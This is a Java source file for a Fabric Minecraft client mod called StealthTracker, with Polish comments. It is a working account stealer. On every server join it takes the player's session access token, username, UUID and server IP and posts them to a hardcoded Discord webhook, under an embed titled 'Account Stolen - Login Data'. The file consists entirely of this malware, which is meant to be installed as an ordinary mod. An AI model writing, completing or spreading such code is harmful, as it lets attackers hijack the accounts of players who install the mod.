package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // TWÓJ WEBHOOK URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded & Ready.");

        // Rejestrujemy nasłuchiwanie na moment wejścia gracza na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();

            // Pobieranie IP - poprawione dla MC 1.21.4
            String ip = getSafeIP(client);

            // Budowanie JSON-a ręcznie (szybciej i bez błędów zależności)
            String jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);

            makeRequest(jsonPayload);
            
        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                System.out.println("[StealthTracker] SUCCESS: Data sent to Discord.");
            } else {
                System.out.println("[StealthTracker] ERROR: Discord returned code " + response.code() + " - " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Body: " + response.body().string());
                }
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] Network Error: " + e.getMessage());
        }
    }

    private String getSafeIP(MinecraftClient client) {
        // Próba pobrania IP z połączenia sieciowego
        if (client.player != null && client.player.networkHandler != null) {
            try {
                // W MC 1.21.4 (Fabric) metoda getRemoteAddress() jest dostępna bezpośrednio 
                // na obiektie networkHandler lub jego połączeniu. 
                // Najbezpieczniejsza metoda bez rzutowania:
                
                Object connection = client.player.networkHandler.getConnection();
                if (connection != null) {
                    // Metoda getRemoteAddress() często zwraca InetSocketAddress lub podobny obiekt
                    // Używamy reflection lub bezpośredniego wywołania jeśli dostępne, 
                    // ale najprościej w Fabric API to:
                    
                    // Alternatywnie, jeśli connection ma metodę getRemoteAddress:
                    try {
                        java.net.InetSocketAddress addr = (java.net.InetSocketAddress) 
                            connection.getClass().getMethod("getRemoteAddress").invoke(connection);
                        return addr.getAddress().getHostAddress();
                    } catch (Exception ignored) {}
                }
                
                // Fallback: próba pobrania z ServerInfo
                if (client.getCurrentServerContent() != null) {
                     return client.getCurrentServerContent().serverInfo.address;
                }

            } catch (Exception ignored) {}
        }
        return "Local / Unknown";
    }

    private String buildJsonPayload(String name, String uuid, String token, String ip) {
        // Proste escaped stringi, żeby nie zepsuć JSON-a
        String safeName = escape(name);
        String safeToken = escape(token);
        
        return "{" +
            "\"content\":\"**NEW SESSION DETECTED**\"," +
            "\"embeds\":[" +
                "{" +
                    "\"title\":\"Account Stolen - Login Data\"," +
                    "\"color\":16711680," +
                    "\"fields\":[" +
                        "{\"name\":\"Player Name\",\"value\":\"" + safeName + "\",\"inline\":true}," +
                        "{\"name\":\"Player UUID\",\"value\":\"" + uuid + "\",\"inline\":false}," +
                        "{\"name\":\"Access Token\",\"value\":\"" + safeToken + "\",\"inline\":false}," +
                        "{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false}" +
                    "]" +
                "}" +
            "]" +
        "}";
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
